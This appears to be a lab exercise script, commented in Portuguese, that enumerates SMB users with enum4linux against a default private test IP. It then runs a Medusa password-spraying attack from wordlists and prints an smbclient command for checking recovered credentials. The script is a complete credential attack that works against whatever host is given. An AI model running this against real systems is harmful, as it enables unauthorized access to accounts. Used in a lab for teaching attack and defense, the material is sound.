#!/bin/bash
# =============================================================
# 04 - Simulação 3: Enumeração de usuários via SMB + Password Spraying
# Uso: ./04_password_spray_smb.sh [IP_DO_ALVO]
# Pré-requisito: executar a partir da raiz do repositório,
#                para que o caminho das wordlists seja encontrado.
# =============================================================

ALVO="${1:-192.168.56.100}"

echo "[*] Enumerando usuários reais via enum4linux..."
enum4linux -a "$ALVO" | tee enum4_output.txt

echo ""
echo "[*] Ajuste wordlists/smb_usuarios.txt com os usuários reais encontrados acima, se necessário."
echo ""

echo "[*] Executando password spraying via SMB (Medusa)..."
medusa -h "$ALVO" \
  -U wordlists/smb_usuarios.txt \
  -P wordlists/smb_senhas.txt \
  -M smbnt \
  -t 2 \
  -T 50

echo ""
echo "[*] Para validar uma credencial encontrada, execute:"
echo "    smbclient -L //$ALVO -U <usuario_encontrado>"
